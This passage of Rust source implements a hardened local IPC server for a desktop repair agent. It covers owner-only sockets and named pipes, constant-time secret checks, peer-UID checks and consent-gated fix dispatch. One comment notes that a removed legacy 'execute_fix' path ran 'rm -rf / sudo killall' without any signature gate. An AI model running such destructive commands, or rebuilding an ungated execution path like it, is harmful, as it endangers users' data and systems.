  info!(path = %secret_path.display(), "IPC secret written");
  Ok(())
}

#[cfg(windows)]
pub(crate) fn current_user_sid_string_for_helper() -> std::io::Result<String> {
  current_user_sid_string()
}

#[cfg(windows)]
#[allow(unsafe_code)]
fn current_user_sid_string() -> std::io::Result<String> {
  use std::ffi::c_void;
  use windows::Win32::Foundation::{CloseHandle, HANDLE, HLOCAL, LocalFree};
  use windows::Win32::Security::Authorization::ConvertSidToStringSidW;
  use windows::Win32::Security::{GetTokenInformation, TOKEN_QUERY, TOKEN_USER, TokenUser};
  use windows::Win32::System::Threading::{GetCurrentProcess, OpenProcessToken};
  use windows::core::PWSTR;

  struct HandleGuard(HANDLE);
  impl Drop for HandleGuard {
    fn drop(&mut self) {
      if !self.0.is_invalid() {
        // SAFETY: `self.0` is an owned process token handle from `OpenProcessToken`.
        let _ = unsafe { CloseHandle(self.0) };
      }
    }
  }

  struct LocalFreeGuard(*mut c_void);
  impl Drop for LocalFreeGuard {
    fn drop(&mut self) {
      if !self.0.is_null() {
        // SAFETY: `self.0` was allocated by a Win32 Convert* API requiring `LocalFree`.
        let _ = unsafe { LocalFree(HLOCAL(self.0)) };
      }
    }
  }

  let mut token = HANDLE::default();
  // SAFETY: `GetCurrentProcess()` returns a pseudo-handle valid for `OpenProcessToken`.
  unsafe { OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token) }.map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("OpenProcessToken failed: {e}"),
    )
  })?;
  let _token_guard = HandleGuard(token);

  let mut needed_len: u32 = 0;
  // First call queries the required buffer size for `TOKEN_USER`.
  let _ = unsafe { GetTokenInformation(token, TokenUser, None, 0, &mut needed_len) };
  if (needed_len as usize) < std::mem::size_of::<TOKEN_USER>() || needed_len > 64 * 1024 {
    return Err(std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      "GetTokenInformation returned invalid buffer length",
    ));
  }
  // Pointer-aligned allocation so `TOKEN_USER` is always properly aligned.
  let mut buf = vec![0usize; (needed_len as usize).div_ceil(std::mem::size_of::<usize>())];
  let buf_bytes = (buf.len() * std::mem::size_of::<usize>()) as u32;
  // SAFETY: `buf` is pointer-aligned and `buf_bytes >= needed_len`.
  unsafe {
    GetTokenInformation(
      token,
      TokenUser,
      Some(buf.as_mut_ptr().cast::<c_void>()),
      buf_bytes,
      &mut needed_len,
    )
  }
  .map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("GetTokenInformation(TokenUser) failed: {e}"),
    )
  })?;

  // SAFETY: `GetTokenInformation(TokenUser)` initialized a `TOKEN_USER` struct at `buf`.
  let token_user = unsafe { std::ptr::read_unaligned(buf.as_ptr().cast::<TOKEN_USER>()) };
  let mut sid_wstr = PWSTR::null();
  // SAFETY: `token_user.User.Sid` is valid for the lifetime of `buf`.
  unsafe { ConvertSidToStringSidW(token_user.User.Sid, &mut sid_wstr) }.map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("ConvertSidToStringSidW failed: {e}"),
    )
  })?;
  let _sid_guard = LocalFreeGuard(sid_wstr.0.cast::<c_void>());
  // SAFETY: `sid_wstr` is a NUL-terminated UTF-16 string allocated by `ConvertSidToStringSidW`.
  unsafe { sid_wstr.to_string() }.map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::InvalidData,
      format!("invalid UTF-16 SID string: {e}"),
    )
  })
}

/// Create a Windows Named Pipe server instance with `.reject_remote_clients(true)`
/// and a protected owner-only DACL (`D:P(A;;GA;;;{current_user_sid})(A;;GA;;;SY)`)
/// so other local users and SMB remote clients cannot open the pipe (#193).
#[cfg(windows)]
#[allow(unsafe_code)]
fn create_owner_only_named_pipe(
  name: &str,
  first_instance: bool,
) -> std::io::Result<tokio::net::windows::named_pipe::NamedPipeServer> {
  use std::ffi::c_void;
  use tokio::net::windows::named_pipe::ServerOptions;
  use windows::Win32::Foundation::{FALSE, HLOCAL, LocalFree};
  use windows::Win32::Security::Authorization::{
    ConvertStringSecurityDescriptorToSecurityDescriptorW, SDDL_REVISION_1,
  };
  use windows::Win32::Security::{PSECURITY_DESCRIPTOR, SECURITY_ATTRIBUTES};
  use windows::core::PCWSTR;

  struct LocalFreeGuard(*mut c_void);
  impl Drop for LocalFreeGuard {
    fn drop(&mut self) {
      if !self.0.is_null() {
        // SAFETY: `self.0` was allocated by `ConvertStringSecurityDescriptorToSecurityDescriptorW`.
        let _ = unsafe { LocalFree(HLOCAL(self.0)) };
      }
    }
  }

  let sid_str = current_user_sid_string()?;

  // Protected DACL (`D:P`) granting GENERIC_ALL strictly to the current user SID
  // and LocalSystem (`SY`); denies Everyone / Users / Authenticated Users / Network.
  let sddl = format!("D:P(A;;GA;;;{sid_str})(A;;GA;;;SY)\0");
  let sddl_wide: Vec<u16> = sddl.encode_utf16().collect();
  let mut sd = PSECURITY_DESCRIPTOR::default();
  // SAFETY: `sddl_wide` is NUL-terminated UTF-16.
  unsafe {
    ConvertStringSecurityDescriptorToSecurityDescriptorW(
      PCWSTR(sddl_wide.as_ptr()),
      SDDL_REVISION_1,
      &mut sd,
      None,
    )
  }
  .map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("ConvertStringSecurityDescriptorToSecurityDescriptorW failed: {e}"),
    )
  })?;
  let _sd_guard = LocalFreeGuard(sd.0);

  let mut sa = SECURITY_ATTRIBUTES {
    nLength: std::mem::size_of::<SECURITY_ATTRIBUTES>() as u32,
    lpSecurityDescriptor: sd.0,
    bInheritHandle: FALSE,
  };

  let mut opts = ServerOptions::new();
  opts.reject_remote_clients(true);
  if first_instance {
    opts.first_pipe_instance(true);
  }
  // SAFETY: `sa` points to a valid `SECURITY_ATTRIBUTES` whose `lpSecurityDescriptor`
  // remains alive across `create_with_security_attributes_raw`.
  unsafe {
    opts.create_with_security_attributes_raw(name, (&mut sa as *mut SECURITY_ATTRIBUTES).cast())
  }
}

/// Derive the secret file path from the socket path.
/// e.g. ~/.justfixit/agent.sock -> ~/.justfixit/agent.secret
pub fn ipc_secret_path(socket_path: &std::path::Path) -> PathBuf {
  socket_path.with_extension("secret")
}

/// Derive the Windows named-pipe name from the socket path, scoped per user SID
/// so another local user cannot squat a globally shared pipe name (#193).
/// MUST match `justfixit-desktop/src-tauri/src/ipc.rs::pipe_name`.
#[cfg(windows)]
pub fn pipe_name(socket_path: &std::path::Path) -> std::io::Result<String> {
  use sha2::{Digest, Sha256};
  let stem = socket_path
    .file_stem()
    .and_then(|s| s.to_str())
    .unwrap_or("agent");
  let sid = current_user_sid_string()?;
  let hash: String = Sha256::digest(sid.as_bytes())
    .iter()
    .take(8)
    .map(|b| format!("{b:02x}"))
    .collect();
  Ok(format!(r"\\.\pipe\justfixit-{stem}-{hash}"))
}

/// Validate the IPC auth token from a JSON-RPC request.
/// Returns true if authentication passes.
fn validate_ipc_auth(params: Option<&serde_json::Value>) -> bool {
  let Some(secret) = IPC_SECRET.get() else {
    // Deny by default when secret not yet initialized (startup race)
    warn!("IPC auth denied: shared secret not yet initialized");
    return false;
  };

  let Some(params) = params else {
    return false;
  };

  let Some(token) = params.get("__ipc_secret").and_then(|v| v.as_str()) else {
    return false;
  };

  let secret_bytes = secret.expose_secret().as_bytes();

  // Constant-time comparison via `subtle` crate to prevent timing attacks.
  // ConstantTimeEq handles length mismatch safely (returns 0 on different lengths).
  use subtle::ConstantTimeEq;
  token.as_bytes().ct_eq(secret_bytes).into()
}

// ---------------------------------------------------------------------------
// Server entry point
// ---------------------------------------------------------------------------

/// Start the IPC server, listening on the given Unix socket path.
///
/// Runs until the `shutdown` watch channel receives `true`.
pub async fn run(
  socket_path: PathBuf,
  mut shutdown: watch::Receiver<bool>,
) -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
  struct SecretFileGuard(PathBuf);
  impl Drop for SecretFileGuard {
    fn drop(&mut self) {
      let _ = std::fs::remove_file(&self.0);
    }
  }

  START_TIME.get_or_init(Instant::now);

  #[cfg(unix)]
  {
    // Ensure socket parent dir is 0o700 and owned by current user BEFORE binding (#193).
    if let Some(parent) = socket_path.parent() {
      ensure_private_dir(parent)?;
    }

    // Refuse symlinks at socket_path and secret_path; clear stale files before bind
    // so clients waiting on `(listener && agent.secret)` never read a stale secret
    // from a prior run.
    let secret_path = ipc_secret_path(&socket_path);
    if let Ok(meta) = std::fs::symlink_metadata(&secret_path) {
      if meta.file_type().is_symlink() {
        return Err(
          std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "refusing to remove symlink at IPC secret path",
          )
          .into(),
        );
      }
      std::fs::remove_file(&secret_path)?;
    }
    if let Ok(meta) = std::fs::symlink_metadata(&socket_path) {
      if meta.file_type().is_symlink() {
        return Err(
          std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "refusing to remove or bind symlink at IPC socket path",
          )
          .into(),
        );
      }
      std::fs::remove_file(&socket_path)?;
    }

    let listener = UnixListener::bind(&socket_path)?;

    // Restrict socket permissions to owner-only (0o600); fail closed if chmod fails (#193).
    {
      use std::os::unix::fs::PermissionsExt;
      let perms = std::fs::Permissions::from_mode(0o600);
      std::fs::set_permissions(&socket_path, perms)?;
    }

    // Initialize in-memory `IPC_SECRET` BEFORE writing `agent.secret` so any client
    // that observes `agent.secret` is guaranteed to authenticate against the exact
    // same secret already active in memory (borrowing directly from `SecretString`
    // without an extra heap `String` copy).
    let effective_secret = IPC_SECRET
      .get_or_init(|| SecretString::from(generate_ipc_secret()))
      .expose_secret();
    write_secret_file(&socket_path, effective_secret)?;
    let _secret_guard = SecretFileGuard(secret_path);

    let expected_uid = current_euid();
    info!(path = %socket_path.display(), "IPC server listening (unix socket, auth + peer-UID enabled)");

    loop {
      if *shutdown.borrow() {
        info!("IPC server shutting down");
        break;
      }
      tokio::select! {
          result = listener.accept() => {
              match result {
                  Ok((stream, _addr)) => {
                      match stream.peer_cred() {
                          Ok(cred) if cred.uid() == expected_uid => {}
                          Ok(cred) => {
                              warn!(
                                  peer_uid = cred.uid(),
                                  expected_uid,
                                  "IPC connection rejected: peer UID mismatch"
                              );
                              continue;
                          }
                          Err(e) => {
                              warn!(error = %e, "IPC connection rejected: unable to verify peer UID");
                              continue;
                          }
                      }
                      let Ok(permit) = IPC_CONN_SEMAPHORE.clone().try_acquire_owned() else {
                          warn!("IPC connection rejected: maximum concurrent connections reached");
                          continue;
                      };
                      debug!("IPC client connected");
                      tokio::spawn(handle_connection(stream, permit));
                  }
                  Err(e) => {
                      error!(error = %e, "failed to accept IPC connection");
                  }
              }
          }
          _ = shutdown.changed() => {
              if *shutdown.borrow() {
                  info!("IPC server shutting down");
                  break;
              }
          }
      }
    }

    // Clean up the socket file (Unix only).
    let _ = std::fs::remove_file(&socket_path);
  }

  #[cfg(windows)]
  {
    let name = pipe_name(&socket_path)?;

    // Bind the first pipe instance with owner-only DACL + reject_remote_clients(true)
    // BEFORE writing `agent.secret`, so a squatting failure never leaves a readable
    // secret on disk (#193).
    let mut server = create_owner_only_named_pipe(&name, true)?;
    let effective_secret = IPC_SECRET
      .get_or_init(|| SecretString::from(generate_ipc_secret()))
      .expose_secret();
    write_secret_file(&socket_path, effective_secret)?;
    let _secret_guard = SecretFileGuard(ipc_secret_path(&socket_path));

    info!(pipe = %name, "IPC server listening (named pipe, owner DACL + local-only + auth enabled)");

    loop {
      if *shutdown.borrow() {
        info!("IPC server shutting down");
        break;
      }
      tokio::select! {
          result = server.connect() => {
              match result {
                  Ok(()) => {
                      let connected = server;
                      server = loop {
                          match create_owner_only_named_pipe(&name, false) {
                              Ok(next) => break next,
                              Err(e) => {
                                  error!(error = %e, "failed to create next IPC pipe instance; retrying");
                                  tokio::time::sleep(std::time::Duration::from_millis(100)).await;
                                  if *shutdown.borrow() {
                                      return Ok(());
                                  }
                              }
                          }
                      };
                      let Ok(permit) = IPC_CONN_SEMAPHORE.clone().try_acquire_owned() else {
                          warn!("IPC connection rejected: maximum concurrent connections reached");
                          drop(connected);
                          continue;
                      };
                      debug!("IPC client connected");
                      tokio::spawn(handle_connection(connected, permit));
                  }
                  Err(e) => {
                      error!(error = %e, "failed to accept IPC connection");
                      server = loop {
                          match create_owner_only_named_pipe(&name, false) {
                              Ok(next) => break next,
                              Err(re_err) => {
                                  error!(error = %re_err, "failed to recreate IPC pipe instance; retrying");
                                  tokio::time::sleep(std::time::Duration::from_millis(100)).await;
                                  if *shutdown.borrow() {
                                      return Ok(());
                                  }
                              }
                          }
                      };
                  }
              }
          }
          _ = shutdown.changed() => {
              if *shutdown.borrow() {
                  info!("IPC server shutting down");
                  break;
              }
          }
      }
    }
  }

  Ok(())
}

// ---------------------------------------------------------------------------
// Connection handler
// ---------------------------------------------------------------------------

/// Read a single `\n`-delimited line bounded strictly to `max_bytes` (#193).
/// Returns `Ok(None)` on EOF, `Ok(Some(line))` on a valid UTF-8 line within the
/// cap, or `Err(reason)` if the line exceeded `max_bytes` or failed I/O/UTF-8.
async fn read_line_bounded<R>(
  reader: &mut BufReader<R>,
  max_bytes: usize,
) -> Result<Option<String>, String>
where
  R: tokio::io::AsyncRead + Unpin,
{
  use tokio::io::AsyncReadExt;

  let mut raw = Vec::new();
  let limit = (max_bytes as u64).saturating_add(1);
  let n = reader
    .take(limit)
    .read_until(b'\n', &mut raw)
    .await
    .map_err(|e| format!("IPC read error: {e}"))?;
  if n == 0 {
    return Ok(None);
  }
  if raw.len() > max_bytes || (raw.len() == max_bytes && !raw.ends_with(b"\n")) {
    return Err(format!(
      "request exceeds maximum line size ({max_bytes} bytes)"
    ));
  }
  let line = String::from_utf8(raw).map_err(|e| format!("non-UTF-8 IPC request: {e}"))?;
  Ok(Some(line))
}

async fn handle_connection<S>(stream: S, _permit: tokio::sync::OwnedSemaphorePermit)
where
  S: tokio::io::AsyncRead + tokio::io::AsyncWrite + Send + Unpin + 'static,
{
  let (reader, mut writer) = tokio::io::split(stream);
  let mut reader = BufReader::new(reader);
  let mut authenticated = false;
  let mut consecutive_failures: u32 = 0;

  loop {
    let timeout = if authenticated {
      IPC_IDLE_READ_TIMEOUT
    } else {
      IPC_INITIAL_READ_TIMEOUT
    };
    let read_res =
      match tokio::time::timeout(timeout, read_line_bounded(&mut reader, MAX_IPC_LINE_BYTES)).await
      {
        Ok(r) => r,
        Err(_) => {
          debug!(
            authenticated,
            "IPC connection timed out waiting for request"
          );
          break;
        }
      };

    match read_res {
      Ok(None) => {
        debug!("IPC client disconnected");
        break;
      }
      Ok(Some(line)) => {
        let response = process_message(line.trim()).await;
        let auth_or_parse_failed = matches!(
          response.error_code(),
          Some(UNAUTHORIZED | PARSE_ERROR | INVALID_REQUEST)
        );
        if auth_or_parse_failed {
          consecutive_failures = consecutive_failures.saturating_add(1);
        } else {
          authenticated = true;
          consecutive_failures = 0;
        }

        let mut out = match serde_json::to_string(&response) {
          Ok(s) => s,
          Err(e) => {
            error!(error = %e, "failed to serialize response");
            break;
          }
        };
        out.push('\n');
        if let Err(e) = writer.write_all(out.as_bytes()).await {
          warn!(error = %e, "failed to write IPC response");
          break;
        }
        if consecutive_failures >= MAX_CONSECUTIVE_AUTH_FAILURES {
          warn!("closing IPC connection after repeated unauthenticated/malformed requests");
          break;
        }
      }
      Err(reason) => {
        warn!(reason = %reason, "IPC line rejected");
        let err_resp = JsonRpcResponse::error(serde_json::Value::Null, INVALID_REQUEST, reason);
        if let Ok(mut out) = serde_json::to_string(&err_resp) {
          out.push('\n');
          let _ = writer.write_all(out.as_bytes()).await;
        }
        break;
      }
    }
  }
}

async fn process_message(raw: &str) -> JsonRpcResponse {
  let req: JsonRpcRequest = match serde_json::from_str(raw) {
    Ok(r) => r,
    Err(_) => {
      return JsonRpcResponse::error(serde_json::Value::Null, PARSE_ERROR, "parse error");
    }
  };

  if req.jsonrpc != "2.0" {
    return JsonRpcResponse::error(req.id, INVALID_REQUEST, "invalid JSON-RPC version");
  }

  // Validate IPC shared secret on every request
  if !validate_ipc_auth(req.params.as_ref()) {
    warn!(method = %req.method, "IPC request rejected: invalid or missing auth token");
    return JsonRpcResponse::error(
      req.id,
      UNAUTHORIZED,
      "unauthorized: invalid or missing IPC secret",
    );
  }

  dispatch(&req.method, req.params.as_ref(), req.id).await
}

// ---------------------------------------------------------------------------
// Method dispatch
// ---------------------------------------------------------------------------

async fn dispatch(
  method: &str,
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  dispatch_with_kid_mode(method, params, id, is_kid_mode_active()).await
}

async fn dispatch_with_kid_mode(
  method: &str,
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
  kid_mode: bool,
) -> JsonRpcResponse {
  if kid_mode && !is_method_allowed_in_kid_mode(method) {
    warn!(method = %method, "IPC method rejected by Kid Mode restriction");
    return JsonRpcResponse::error(id, KID_MODE_RESTRICTED, "Kid mode restriction");
  }
  match method {
    "health" => handle_health(id).await,
    "diagnose" => handle_diagnose(id).await,
    "scan" => handle_scan(params, id).await,
    // FIX-H / SEC-CRIT-2: the legacy unsigned `execute_fix` RCE path was
    // removed (ran rm -rf / sudo killall with no signature gate and only a
    // presence-check on the consent token). Old desktop clients that still
    // send it get a clear deprecation error; all real fixes now route through
    // the gated `approve_and_execute_fix` (AI) or `minecraft_apply_fix` paths,
    // both of which run through the signed, whitelisted, argv executor.
    "execute_fix" => JsonRpcResponse::error(
      id,
      INVALID_REQUEST,
      "execute_fix was removed (unsigned execution path). \
       Use propose_fix + approve_and_execute_fix instead.",
    ),
    "propose_fix" => handle_propose_fix(params, id).await,
    "approve_and_execute_fix" => handle_approve_and_execute_fix(params, id).await,
    // AGNT-03 hookup: the generic, package-agnostic certified-fix flow
    // (route -> cache -> load_verified -> execute_package_gated). Reuses the
    // same consent + kill-switch + signature gating as the AI path; no ungated
    // path is introduced at the IPC boundary.
    "request_discover_consent" => handle_request_discover_consent(params, id),
    "discover_and_fix" => handle_discover_and_fix(params, id).await,
    "knowledge_status" => handle_knowledge_status(id).await,
    "get_history" => handle_get_history(params, id).await,
    "get_settings" => handle_get_settings(id),
    // Steam: both are READ-ONLY. Scanning and diagnosing change nothing, so
    // they carry no consent gate — the gate belongs on the fix that follows.
    "steam_scan" => handle_steam_scan(params, id),
    "steam_diagnose" => handle_steam_diagnose(params, id),
    // Launching a game takes over the screen, so this is only ever done
    // when explicitly asked — never appended silently to a fix.
    "steam_verify_launch" => handle_steam_verify_launch(params, id).await,
    // Instance detection walks launcher directories; keep it off the async
    // workers so one slow disk can't stall every other connection.
    "minecraft_detect_instances" => {
      let fallback_id = id.clone();
      tokio::task::spawn_blocking(move || handle_minecraft_detect_instances(id))
        .await
        .unwrap_or_else(|e| {
          JsonRpcResponse::error(
            fallback_id,
            INTERNAL_ERROR,
            format!("minecraft instance detection failed: {e}"),
          )
        })
    }
    "minecraft_scan_issues" => handle_minecraft_scan_issues(params, id).await,
    // SEC-CRIT-1: request_minecraft_consent mints a CSPRNG token server-side and
    // stores it in AI_CONSENT_TOKENS. minecraft_apply_fix then looks up + consumes
    // that stored token, so expected always comes from server state, never from
    // the caller. This replaces the previous token(t.clone(), t.clone()) no-op.
    "request_minecraft_consent" => handle_request_minecraft_consent(id),
    "minecraft_apply_fix" => handle_minecraft_apply_fix(params, id).await,
    "get_model_status" => handle_get_model_status(id).await,
    "download_model" => handle_download_model(id).await,
    // Pick-list #7: rollback is a system-mutating path (bulk file restore) and
    // is gated exactly like the other mutating IPC methods — a server-minted,
    // single-use, target-bound consent token + the on-disk kill switch.
    // request_rollback_consent mints the token; rollback_fix consumes it.
    "request_rollback_consent" => handle_request_rollback_consent(params, id),
    "rollback_fix" => handle_rollback_fix(params, id).await,
    // Runtime cloud auth token handoff from desktop Rust shell (in-memory only,
    // never persisted to disk, never exposed to WebView — D-10, #204).
    "set_auth_token" => handle_set_auth_token(params, id),
    _ => JsonRpcResponse::error(
      id,
      METHOD_NOT_FOUND,
      format!("method not found: {}", method),
    ),
  }
}

/// Test-only entry to the method dispatch `match` (bypasses the socket + auth
/// layer). Used to prove a method name is registered (not `METHOD_NOT_FOUND`).
pub async fn dispatch_for_test(
  method: &str,
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  dispatch(method, params, id).await
}

/// Test-only entry to the method dispatch gate with an explicit `kid_mode` flag
/// so parallel tests never mutate process-wide `JUSTFIXIT_KID_MODE` env state.
pub async fn dispatch_for_test_with_kid_mode(
  method: &str,
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
  kid_mode: bool,
) -> JsonRpcResponse {
  dispatch_with_kid_mode(method, params, id, kid_mode).await
}

// ---------------------------------------------------------------------------
// Method handlers
// ---------------------------------------------------------------------------

/// Internal error code for collection failures.
const INTERNAL_ERROR: i32 = -32603;

async fn handle_health(id: serde_json::Value) -> JsonRpcResponse {
  let system_state = match diagnostics::shared_system_state().await {
    Ok(s) => s,
    Err(e) => {
      warn!(error = %e, "health: failed to collect system state");
      return JsonRpcResponse::error(id, INTERNAL_ERROR, format!("diagnostics failed: {e}"));
    }
  };

  let score = health::compute_health_score(&system_state);
  let value = score.value();
  let status = match value {
    80..=100 => "healthy",
    60..=79 => "fair",
    40..=59 => "needs_attention",
    _ => "critical",
  };

  let uptime_seconds = START_TIME.get().map(|t| t.elapsed().as_secs()).unwrap_or(0);

  let avg_disk: f32 = if system_state.disks.is_empty() {
    0.0
  } else {
    system_state
      .disks
      .iter()
      .map(|d| d.usage_percent)
      .sum::<f32>()
      / system_state.disks.len() as f32
  };

  debug!(score = value, status, uptime_seconds, "health response");

  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "score": value,
        "status": status,
        "uptime_seconds": uptime_seconds,
        "cpu_percent": system_state.cpu.usage_percent,
        "memory_percent": system_state.memory.usage_percent,
        "disk_percent": avg_disk
    }),
  )
}

async fn handle_diagnose(id: serde_json::Value) -> JsonRpcResponse {
  let system_state = match diagnostics::collect_system_state().await {
    Ok(s) => s,
    Err(e) => {
      warn!(error = %e, "diagnose: failed to collect system state");
      return JsonRpcResponse::error(id, INTERNAL_ERROR, format!("diagnostics failed: {e}"));
    }
  };

  let score = health::compute_health_score(&system_state);
  let diagnostic_id = uuid::Uuid::new_v4().to_string();
  let mut problems = Vec::new();
  let mut consent_tokens = serde_json::Map::new();

  if system_state.cpu.usage_percent > 80.0 {
    let problem_id = format!("cpu-{}", &diagnostic_id[..8]);
    consent_tokens.insert(
      problem_id.clone(),
      serde_json::Value::String(generate_consent_token()),
    );
    problems.push(serde_json::json!({
        "id": problem_id,
        "title": "High CPU usage",
        "description": format!(
            "CPU usage is at {:.1}%, which may slow down your computer.",
            system_state.cpu.usage_percent
        ),
        "severity": if system_state.cpu.usage_percent > 95.0 { "critical" } else { "warning" },
        "confidence": 0.9,
        "category": "performance"
    }));
  }

  if system_state.memory.usage_percent > 80.0 {
    let problem_id = format!("mem-{}", &diagnostic_id[..8]);
    consent_tokens.insert(
      problem_id.clone(),
      serde_json::Value::String(generate_consent_token()),
    );
    problems.push(serde_json::json!({
        "id": problem_id,
        "title": "High memory usage",
        "description": format!(
            "Memory usage is at {:.1}%. Applications may become unresponsive.",
            system_state.memory.usage_percent
        ),
        "severity": if system_state.memory.usage_percent > 95.0 { "critical" } else { "warning" },
        "confidence": 0.9,
        "category": "performance"
    }));
  }

  for disk in &system_state.disks {
    if disk.usage_percent > 90.0 {
      let problem_id = format!("disk-{}", &diagnostic_id[..8]);
      consent_tokens.insert(
        problem_id.clone(),
        serde_json::Value::String(generate_consent_token()),
      );
      let available_gb = disk.available_bytes as f64 / 1_073_741_824.0;
      problems.push(serde_json::json!({
          "id": problem_id,
          "title": format!("Low disk space on {}", disk.mount_point),
          "description": format!(
              "Disk '{}' is {:.1}% full with only {:.1} GB remaining.",
              disk.mount_point, disk.usage_percent, available_gb
          ),
          "severity": if disk.usage_percent > 95.0 { "critical" } else { "warning" },
          "confidence": 0.95,
          "category": "storage"
      }));
      break; // one disk problem per diagnostic
    }
  }

  let any_up = system_state.network.iter().any(|n| n.is_up);
  if !any_up && !system_state.network.is_empty() {
    let problem_id = format!("net-{}", &diagnostic_id[..8]);
    consent_tokens.insert(
      problem_id.clone(),
      serde_json::Value::String(generate_consent_token()),
    );
    problems.push(serde_json::json!({
        "id": problem_id,
        "title": "No network connectivity",
        "description": "No active network interfaces detected. Internet access may be unavailable.",
        "severity": "critical",
        "confidence": 0.85,
        "category": "network"
    }));
  }

  // --- Mac-specific scans (run in parallel for speed) ---
  let diag_id = diagnostic_id.clone();
  let mac_scans = tokio::task::spawn_blocking(move || run_mac_scans(&diag_id));
  if let Ok(mac_results) = mac_scans.await {
    for (problem, token) in mac_results {
      if let Some(pid) = problem.get("id").and_then(|v| v.as_str()) {
        consent_tokens.insert(pid.to_string(), serde_json::Value::String(token));
      }
      problems.push(problem);
    }
  }

  // --- Active verified signature pack evaluation (ADR-018 Phase 4) ---
  // Pass cloned problem indicators rather than moving `problems` so native
  // diagnostic findings survive intact even if `spawn_blocking` returns JoinError.
  let (sig_eval, signature_matches) =
    if let Some(base_dir) = dirs::home_dir().map(|h| h.join(".justfixit")) {
      let diag_id = diagnostic_id.clone();
      let state_for_sig = system_state.clone();
      let problem_indicators = crate::scanner::collect_indicators_from_problem_values(&problems);
      match tokio::task::spawn_blocking(move || {
        let ring = crate::scanner::resolve_device_ring_fail_closed();
        let trusted_keys = crate::cache::resolve_all_trusted_jfx_keys();
        let mut sig_problems = Vec::new();
        let (eval, enriched) = crate::scanner::enrich_diagnose_with_signature_packs(
          &diag_id,
          &state_for_sig,
          &mut sig_problems,
          &base_dir,
          ring,
          &trusted_keys,
          &problem_indicators,
        );
        (sig_problems, eval, enriched)
      })
      .await
      {
        Ok((sig_problems, eval, enriched)) => {
          problems.extend(sig_problems);
          (Some(eval), enriched)
        }
        Err(e) => {
          warn!(error = %e, "diagnose signature-pack task failed closed");
          (
            Some(crate::cache::SignatureEvaluation {
              status: crate::cache::SignatureEvaluationStatus::FailedClosed,
              packs_loaded: 0,
              rules_evaluated: 0,
              matches: Vec::new(),
              error: Some(format!("signature-pack evaluation task failed: {e}")),
            }),
            Vec::new(),
          )
        }
      }
    } else {
      (None, Vec::new())
    };

  // Read-only `diagnose` must NOT mint executable consent tokens in `AI_CONSENT_TOKENS` (#193).
  // Mutating fix flows mint kind-isolated, plan-bound tokens via `propose_fix` / `request_*_consent`.
  let _ = consent_tokens;

  debug!(
      diagnostic_id = %diagnostic_id,
      score = score.value(),
      problem_count = problems.len(),
      signature_match_count = signature_matches.len(),
      "diagnose response"
  );

  build_diagnose_response(
    id,
    diagnostic_id,
    problems,
    sig_eval.as_ref(),
    &signature_matches,
  )
}

fn signature_pack_status_json(
  eval: Option<&crate::cache::SignatureEvaluation>,
) -> serde_json::Value {
  match eval {
    Some(e) => serde_json::json!({
      "status": e.status,
      "packs_loaded": e.packs_loaded,
      "rules_evaluated": e.rules_evaluated,
      "error": e.error,
    }),
    None => serde_json::json!({
      "status": "unavailable",
      "packs_loaded": 0,
      "rules_evaluated": 0,
      "error": "agent data directory unavailable",
    }),
  }
}

fn build_diagnose_response(
  id: serde_json::Value,
  diagnostic_id: String,
  problems: Vec<serde_json::Value>,
  sig_eval: Option<&crate::cache::SignatureEvaluation>,
  signature_matches: &[crate::scanner::EnrichedSignatureMatch],
) -> JsonRpcResponse {
  let empty_consent_tokens = serde_json::Map::new();
  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "diagnostic_id": diagnostic_id,
        "problems": problems,
        "signature_matches": signature_matches,
        "signature_pack_status": signature_pack_status_json(sig_eval),
        "consent_tokens": empty_consent_tokens
    }),
  )
}

/// Context for evaluating active verified `.jfxsig.gz` signature packs in
/// `scan` / `diagnose` IPC response builders.
#[derive(Debug, Clone, Copy)]
pub struct SignatureEvalContext<'a> {
  pub base_dir: Option<&'a std::path::Path>,
  pub device_ring: crate::cache::RolloutRing,
  pub trusted_pubkeys_hex: &'a [String],
}

fn build_scan_response(
  id: serde_json::Value,
  result: crate::scanner::ScanResult,
  sig_eval: Option<&crate::cache::SignatureEvaluation>,
  signature_matches: &[crate::scanner::EnrichedSignatureMatch],
) -> JsonRpcResponse {
  // Read-only `scan` must NOT mint executable consent tokens in `AI_CONSENT_TOKENS` (#193).
  let empty_consent_tokens = serde_json::Map::new();

  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "diagnostic_id": result.diagnostic_id,
        "scan_type": "native",
        "issues_found": result.issues_found,
        "scan_duration_ms": result.scan_duration_ms,
        "checks_run": result.checks_run,
        "problems": result.issues,
        "signature_matches": signature_matches,
        "signature_pack_status": signature_pack_status_json(sig_eval),
        "consent_tokens": empty_consent_tokens,
    }),
  )
}

/// Evaluate active verified `.jfxsig.gz` signature packs against a [`ScanResult`]
/// and construct the canonical `scan` JSON-RPC response.
///
/// Exposed for deterministic integration testing with explicit [`SignatureEvalContext`].
pub fn build_scan_response_with_signature_packs(
  id: serde_json::Value,
  mut result: crate::scanner::ScanResult,
  sig_ctx: SignatureEvalContext<'_>,
  extra_indicators: &[String],
) -> JsonRpcResponse {
  let (sig_eval, signature_matches) = match sig_ctx.base_dir {
    Some(dir) => {
      let (eval, enriched) = crate::scanner::enrich_scan_result_with_signature_packs(
        &mut result,
        dir,
        sig_ctx.device_ring,
        sig_ctx.trusted_pubkeys_hex,
        extra_indicators,
      );
      (Some(eval), enriched)
    }
    None => (None, Vec::new()),
  };

  build_scan_response(id, result, sig_eval.as_ref(), &signature_matches)
}

/// Evaluate active verified `.jfxsig.gz` signature packs against a `diagnose`
/// snapshot and construct the canonical `diagnose` JSON-RPC response.
///
/// Exposed for deterministic integration testing with explicit [`SignatureEvalContext`].
